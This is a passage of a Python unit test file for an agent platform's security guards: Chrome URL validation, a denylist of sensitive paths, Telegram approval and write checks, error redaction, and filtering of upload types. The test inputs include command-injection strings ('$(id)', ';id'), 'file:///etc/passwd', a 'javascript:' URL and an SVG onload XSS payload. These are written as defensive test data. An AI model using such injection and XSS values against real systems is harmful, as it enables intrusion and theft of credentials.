                     mock.patch.dict(os.environ, {"GMAIL_ALLOW_DRAFT_ATTACHMENTS": ""}, clear=False):
                    with self.assertRaises(PermissionError):
                        gmail_mcp._tool_create_draft({
                            "to": "x@example.com",
                            "subject": "s",
                            "body": "b",
                            "attachment_paths": [str(good)],
                        })

    def test_chrome_url_validation_and_launcher_quoting(self) -> None:
        self.assertEqual(chrome_profiles.validate_chrome_start_url("https://example.com/app"), "https://example.com/app")
        self.assertEqual(chrome_profiles.validate_chrome_start_url("about:blank"), "about:blank")
        for bad in ("--load-extension=/tmp/evil", "file:///etc/passwd", "javascript:alert(1)", "https://a.com;id", "https://a.com $(id)"):
            with self.assertRaises(ValueError, msg=f"Expected rejection for Chrome URL: {bad}"):
                chrome_profiles.validate_chrome_start_url(bad)

        args = chrome_profiles.build_chrome_args("/tmp/p", 9222, "https://example.com")
        self.assertEqual(args[-2:], ["--", "https://example.com"])

        script = chrome_profiles._render_launcher_script("demo-profile", 9226, "https://example.com")
        self.assertIn('open --wait-ready -- "$PROFILE_NAME" "$START_URL"', script)
        self.assertNotIn('exec "$CHROME_BIN"', script)

    def test_unified_sensitive_path_denylist(self) -> None:
        for p in (
            "shared/chrome-profiles/shared/Cookies",
            ".chrome-qa/Local State",
            "dashboard/data/web-qa-accounts.json",
            "shared/credentials/dashboard-auth.json",
            "projects/app/.env.production",
        ):
            self.assertTrue(path_policy.is_sensitive_path(p), f"path_policy missed {p}")
        self.assertFalse(path_policy.is_sensitive_path("projects/app/.env.example"))
        self.assertTrue(workspace_api.is_blocked_relative_path(("shared", "chrome-profiles", "shared"), "Cookies"))
        self.assertTrue(workspace_api.is_blocked_relative_path((".chrome-qa",), "Local State"))
        self.assertTrue(workspace_api.is_blocked_relative_path(("dashboard", "data"), "web-qa-accounts.json"))

    def test_telegram_approve_requires_matching_hash8_and_mtproto_write_guards(self) -> None:
        cp_mock = mock.MagicMock()
        cp_mock.approval.get_run_diff.return_value = {"diff_hash": "deadbeef1234567890abcdef"}
        cp_mock.approval.decide_approval.return_value = {"execution_status": "merged"}

        sent: list[str] = []
        ag = SoftwareFactoryTelegramAgent(
            cp_mock,
            sf_root=SF_ROOT,
            http_call=lambda _tok, _m, params=None, _t=15.0: (sent.append(str((params or {}).get("text") or "")), {"ok": True})[1],
        )

        # Missing hash8 -> rejected!
        r_nohash = ag._cmd_decide_approval("tok", "123", "run_1", approve=True)
        self.assertFalse(r_nohash["ok"])
        self.assertEqual(r_nohash["error"], "missing_or_invalid_hash8")

        # Stale/mismatched hash8 -> rejected!
        r_stale = ag._cmd_decide_approval("tok", "123", "run_1 11223344", approve=True)
        self.assertFalse(r_stale["ok"])
        self.assertEqual(r_stale["error"], "diff_hash_mismatch")

        # Matching hash8 -> accepted & passes full expected_diff_hash!
        r_ok = ag._cmd_decide_approval("tok", "123", "run_1 deadbeef", approve=True)
        self.assertTrue(r_ok["ok"])
        cp_mock.approval.decide_approval.assert_called_once()

        # MTProto _tool_list_my_bots blocked when TELEGRAM_ALLOW_WRITE=false
        with mock.patch.object(
            telegram_mtproto_mcp,
            "_resolve_profile_env",
            return_value=({"TELEGRAM_ALLOW_WRITE": "false"}, {"id": "p1"}, True),
        ):
            res_bots = asyncio.run(telegram_mtproto_mcp._tool_list_my_bots({}))
            self.assertFalse(res_bots["ok"])
            self.assertIn("TELEGRAM_ALLOW_WRITE", res_bots["error"])

        # TELEGRAM_ALLOWED_WRITE_CHATS allowlist check
        ok_chat, _ = telegram_mtproto_mcp._is_chat_allowed_for_write(
            {"TELEGRAM_ALLOWED_WRITE_CHATS": "5006934207, @my_admin"},
            "5006934207",
        )
        self.assertTrue(ok_chat)
        bad_chat, _ = telegram_mtproto_mcp._is_chat_allowed_for_write(
            {"TELEGRAM_ALLOWED_WRITE_CHATS": "5006934207"},
            "999999999",
        )
        self.assertFalse(bad_chat)

    def test_chat_upload_validation_and_control_plane_500_redaction(self) -> None:
        # 1) Control plane 500 error helper redacts raw exception details
        captured = {}

        class _FakeHandler:
            def _json_response(self, data, status=200):
                captured["status"] = status
                captured["data"] = data

        cp_routes._send_internal_error(_FakeHandler(), RuntimeError("SENSITIVE_DB_PATH_/Volumes/secret"))
        self.assertEqual(captured["status"], 500)
        self.assertNotIn("SENSITIVE_DB_PATH", captured["data"]["error"])
        self.assertTrue(str(captured["data"].get("error_id", "")).startswith("err_"))

        # 2) Chat attachment upload rejects .svg / .html / fake PNG magic bytes
        with tempfile.TemporaryDirectory(prefix="sf_p15_up_") as td:
            cp_mock = mock.MagicMock()
            cp_mock.chat.get_conversation_detail.return_value = {"conversation": {"id": "conv1"}}
            cp_mock.guard.config.review_snapshots_dir = Path(td)
            cp_mock.guard.assert_volume_identity = lambda *_a, **_kw: None

            class _FakeChatHandler:
                def __init__(self):
                    self.status = 0
                    self.data = {}

                def _cp(self):
                    return cp_mock

                def _json_response(self, data, status=200):
                    self.status = status
                    self.data = data

            h_svg = _FakeChatHandler()
            chat_routes.handle_chat_post(
                h_svg,
                "/api/conversations/conv1/attachments",
                {"filename": "xss.svg", "data_base64": base64.b64encode(b"<svg onload=alert(1)>").decode()},
                dash_server,
            )
            self.assertEqual(h_svg.status, 415)

            h_fake_png = _FakeChatHandler()
            chat_routes.handle_chat_post(
                h_fake_png,
                "/api/conversations/conv1/attachments",
                {"filename": "fake.png", "data_base64": base64.b64encode(b"<html>not a png</html>").decode()},
                dash_server,
            )
            self.assertEqual(h_fake_png.status, 415)

            h_good_png = _FakeChatHandler()
            valid_png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"
            chat_routes.handle_chat_post(
                h_good_png,
                "/api/conversations/conv1/attachments",
                {"filename": "ok.png", "data_base64": base64.b64encode(valid_png).decode()},
                dash_server,
            )
            self.assertEqual(h_good_png.status, 201)


if __name__ == "__main__":
    unittest.main()
